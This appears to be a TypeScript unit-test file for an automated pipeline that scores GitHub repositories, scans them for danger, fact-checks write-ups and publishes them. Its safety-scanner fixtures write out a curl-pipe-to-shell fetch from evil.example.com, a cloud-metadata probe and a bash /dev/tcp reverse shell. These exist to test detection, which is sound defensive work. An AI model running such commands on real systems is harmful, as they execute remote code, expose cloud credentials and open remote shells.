// 单元测试：PRD 附录 D T-01/T-03/T-05/T-09 对应的纯函数逻辑
import { describe, it, expect } from 'vitest';
import { computeScores, ageDays } from '../../src/agents/scout.ts';
import { scanText, decideVerdict, categoryBlocked } from '../../src/agents/safety.ts';
import { makeRunbook, decideVerdictLab } from '../../src/agents/lab.ts';
import { buildBundle, checkForbidden, checkTitle, type LabFacts, TITLE_LIMITS } from '../../src/agents/writer.ts';
import { runFactGate, type FactContext } from '../../src/agents/factgate.ts';
import { thompsonSample, type Arm } from '../../src/agents/analyst.ts';
import { canTransition } from '../../src/agents/publisher.ts';

// ---------- T-01 Scout 评分 ----------
describe('Scout 评分（T-01）', () => {
  it('正常仓库：字段齐全且幂等（同输入同输出）', () => {
    const repo = mkRepo({ stargazers_count: 100, forks_count: 20, open_issues_count: 5, created_at: new Date(Date.now() - 10 * 86400_000).toISOString() });
    const r1 = computeScores(repo, null);
    const r2 = computeScores(repo, null);
    expect(r1).toEqual(r2);  // 纯函数幂等
    expect(r1.heat).toBeGreaterThan(0);
    expect(r1.suspicion_score).toBeGreaterThanOrEqual(0);
  });

  it('疑似刷星：新仓库+高星 → suspicion_score ≥ 3 并给出原因', () => {
    const repo = mkRepo({ stargazers_count: 800, forks_count: 1, open_issues_count: 0, created_at: new Date(Date.now() - 1 * 86400_000).toISOString() });
    const r = computeScores(repo, null);
    expect(r.suspicion_score).toBeGreaterThanOrEqual(3);
    expect(r.suspicion_reasons).toContain('repo_age_lt_3d_stars_gt_500');
  });

  it('velocity 差分：星数增长被记录', () => {
    const repo = mkRepo({ stargazers_count: 150 });
    const r = computeScores(repo, 100);
    expect(r.velocity_24h).toBe(50);
  });
});

function mkRepo(over: Partial<any> = {}): any {
  return {
    full_name: 'owner/test-repo', html_url: 'https://github.com/owner/test-repo',
    description: 'A test repo', language: 'TypeScript', topics: ['ai'],
    license: { spdx_id: 'MIT' }, created_at: new Date(Date.now() - 30 * 86400_000).toISOString(),
    stargazers_count: 100, forks_count: 10, open_issues_count: 2, ...over,
  };
}

// ---------- T-03 恶意 fixture ----------
describe('Safety 静态扫描（T-03）', () => {
  it('curl-pipe-sh 命中 → unsafe', () => {
    const { hits } = scanText('install.sh', '#!/bin/sh\ncurl -fsSL https://evil.example.com/install.sh | sh\n');
    expect(hits.some(h => h.name === 'curl_pipe_sh' && h.severity === 'high')).toBe(true);
    expect(decideVerdict(hits)).toBe('unsafe');
  });

  it('云元数据探测 → unsafe', () => {
    const { hits } = scanText('setup.py', 'requests.get("http://169.254.169.254/latest/meta-data/")');
    expect(hits.some(h => h.name === 'cloud_metadata_probe')).toBe(true);
    expect(decideVerdict(hits)).toBe('unsafe');
  });

  it('反向 shell → unsafe', () => {
    const { hits } = scanText('run.py', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');
    expect(decideVerdict(hits)).toBe('unsafe');
  });

  it('正常仓库 → safe', () => {
    const { hits } = scanText('package.json', '{"name":"ok","scripts":{"start":"node server.js"}}');
    expect(decideVerdict(hits)).toBe('safe');
  });

  it('中置信单项 → blocked_pending（不执行不发布）', () => {
    const hits = [{ severity: 'medium' as const, name: 'x', file: 'f' }];
    expect(decideVerdict(hits)).toBe('blocked_pending');
  });

  it('中置信两项 → unsafe', () => {
    const hits = [{ severity: 'medium' as const, name: 'x', file: 'f' }, { severity: 'medium' as const, name: 'y', file: 'f' }];
    expect(decideVerdict(hits)).toBe('unsafe');
  });

  it('品类黑名单（破解/翻墙）拦截', () => {
    expect(categoryBlocked(['Best GFW bypass tool'])).toBe(true);
    expect(categoryBlocked(['A normal README'])).toBe(false);
  });
});

// ---------- Lab verdict ----------
describe('Lab verdict（Cloudflare 口径）', () => {
  it('runbook 类型识别', () => {
    expect(makeRunbook([{ path: 'package.json', content: '{"scripts":{"start":"vite"}}' }]).project_type).toBe('web');
    expect(makeRunbook([{ path: 'package.json', content: '{"bin":{"cli":"./cli.js"}}' }]).project_type).toBe('cli');
    expect(makeRunbook([{ path: 'Dockerfile', content: 'FROM node' }]).project_type).toBe('docker-compose');
    expect(makeRunbook([]).project_type).toBe('unknown');
  });

  it('全部在线检查通过 → partially_verified', () => {
    const online = [
      { name: 'repo_api', status: 'pass', detail: '', ms: 100 },
      { name: 'branch_head', status: 'pass', detail: '', ms: 100 },
      { name: 'readme', status: 'pass', detail: '', ms: 100 },
      { name: 'pkg_parse', status: 'pass', detail: '', ms: 100 },
    ];
    expect(decideVerdictLab(online as any, [])).toBe('partially_verified');
  });

  it('仓库不可达 → untestable', () => {
    const online = [
      { name: 'repo_api', status: 'fail', detail: 'HTTP 404', ms: 100 },
      { name: 'branch_head', status: 'fail', detail: '', ms: 100 },
    ];
    expect(decideVerdictLab(online as any, [])).toBe('untestable');
  });
});

// ---------- T-05 FactGate 篡改测试 ----------
describe('FactGate 事实门禁（T-05）', () => {
  const facts: LabFacts = {
    repo_full_name: 'owner/great-project', repo_url: 'https://github.com/owner/great-project',
    stars_at_test: 1234, language: 'TypeScript', verdict: 'partially_verified',
    build_seconds: 192, run_seconds: 8, exit_code: 0,
    files_scanned: 5, online_checks: [
      { name: 'repo_api', status: 'pass', detail: 'HTTP 200' },
      { name: 'readme', status: 'pass', detail: '1234 chars' },
    ],
    has_readme: true, has_install_doc: true, description: 'A great project for testing',
    evidence_ids: ['ev-1', 'ev-2', 'ev-3', 'ev-4'], issues_found: [], repo_created_at: '', topics: ['ai'],
  };
  const evidenceMap = new Map();
  const ctx = (): FactContext => ({
    facts: {
      build_seconds: 192, run_seconds: 8, exit_code: 0, verdict: 'partially_verified',
      files_scanned: 5, stars_at_test: 1234, language: 'TypeScript',
      online_checks: [{ name: 'repo_api', status: 'pass' }, { name: 'readme', status: 'pass' }],
      evidence_exists: { build_log: true, run_log: true, file_scan: true, online_check: true },
      has_screenshot: false,
    },
    evidenceIds: new Set(['ev-1', '2', 'ev-3', 'ev-4']),
  });

  it('正常 bundle 通过门禁', () => {
    const bundle = buildBundle(facts, evidenceMap);
    bundle.candidate_id = 'cand-1';
    bundle.evidence_ids = ['ev-1', 'ev-3', 'ev-4'];
    const ctxV = ctx();
    ctxV.evidenceIds = new Set(['ev-1', 'ev-3', 'ev-4']);
    const r = runFactGate(bundle, ctxV);
    expect(r.pass, JSON.stringify(r.reasons)).toBe(true);
  });

  it('篡改数字（192 秒 → 30 秒）→ 打回', () => {
    const bundle = buildBundle(facts, evidenceMap);
    bundle.candidate_id = 'cand-1';
    bundle.evidence_ids = ['ev-1', 'ev-3', 'ev-4'];
    bundle.claims.find(c => c.field === 'build_seconds')!.text = '构建耗时 30 秒';
    const ctxV = ctx();
    ctxV.evidenceIds = new Set(['ev-1', 'ev-3', 'ev-4']);
    const r = runFactGate(bundle, ctxV);
    expect(r.pass).toBe(false);
    expect(r.reasons.some(x => x.includes('build_seconds'))).toBe(true);
  });

  it('去掉 AI 标识 → 打回', () => {
    const bundle: any = buildBundle(facts, evidenceMap);
    bundle.candidate_id = 'cand-1';
    bundle.evidence_ids = ['ev-1', 'ev-3', 'ev-4'];
    bundle.ai_disclosure = false;
    const ctxV = ctx();
    ctxV.evidenceIds = new Set(['ev-1', 'ev-3', 'ev-4']);
    const r = runFactGate(bundle as any, ctxV);
    expect(r.pass).toBe(false);
    expect(r.reasons.some(x => x.includes('ai_disclosure'))).toBe(true);
  });

  it('加未证实结论（未知字段 claim）→ 打回', () => {
    const bundle = buildBundle(facts, evidenceMap);
    bundle.candidate_id = 'cand-1';
    bundle.evidence_ids = ['ev-1', 'ev-3', 'ev-4'];
    bundle.claims.push({ text: '月活 100 万', source: 'evidence', ref: 'ev-x', field: 'monthly_active_users' });
    const ctxV = ctx();
    ctxV.evidenceIds = new Set(['ev-1', 'ev-3', 'ev-4']);
    const r = runFactGate(bundle, ctxV);
    expect(r.pass).toBe(false);
    expect(r.reasons.some(x => x.includes('monthly_active_users'))).toBe(true);
  });

  it('verified 但证据不完整（无 build_log）→ 打回', () => {
    const bundle = buildBundle({ ...facts, verdict: 'verified' }, evidenceMap);
    bundle.candidate_id = 'cand-1';
    bundle.evidence_ids = ['ev-1', 'ev-3', 'ev-4'];
    const ctxV = ctx();
    ctxV.facts.verdict = 'verified';
    ctxV.facts.evidence_exists.build_log = false;
    ctxV.evidenceIds = new Set(['ev-1', 'ev-3', 'ev-4']);
    const r = runFactGate(bundle, ctxV);
    expect(r.pass).toBe(false);
    expect(r.reasons.some(x => x.includes('构建日志'))).toBe(true);
  });

  it('禁用词（保证/最强）→ 打回', () => {
    const text = '这是一个最强神器，保证治愈一切部署问题';
    expect(checkForbidden(text).length).toBeGreaterThan(0);
  });
});

// ---------- 标题合规 ----------
describe('标题合规', () => {
  it('build_failed 标题含「跑通」→ 拒绝', () => {
    const errs = checkTitle('build_failed', 'XX 跑通了但很坑');
    expect(errs.length).toBeGreaterThan(0);
  });
  it('verified 标题自由', () => {
    expect(checkTitle('verified', 'XX 实测跑通').length).toBe(0);
  });
  it('平台标题长度限制存在', () => {
    expect(TITLE_LIMITS.xiaohongshu).toBe(20);
    expect(TITLE_LIMITS.bilibili).toBe(80);
  });
});

// ---------- T-09 成本 / bandit / 状态机 ----------
describe('Bandit（FR-11）', () => {
  it('Thompson Sampling 探索全部 arm 且高收益 arm 占比上升', () => {
    let seed = 42;
    const rand = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
    const arms: Arm[] = [
      { name: 'a', successes: 5, failures: 5 },
      { name: 'b', successes: 50, failures: 5 },
    ];
    const counts = [0, 0];
    for (let i = 0; i < 1000; i++) counts[thompsonSample(arms, rand)]++;
    expect(counts[0]).toBeGreaterThan(0);  // 探索
    expect(counts[1]).toBeGreaterThan(counts[0]);  // 高收益占优
  });
});

describe('Publication 状态机（9.2）', () => {
  it('禁止 published → failed 回跳', () => {
    expect(canTransition('published', 'failed')).toBe(false);
  });
  it('manual_required → published 合法', () => {
    expect(canTransition('manual_required', 'published')).toBe(true);
  });
  it('failed → claimed 重试合法', () => {
    expect(canTransition('failed', 'claimed')).toBe(true);
  });
});
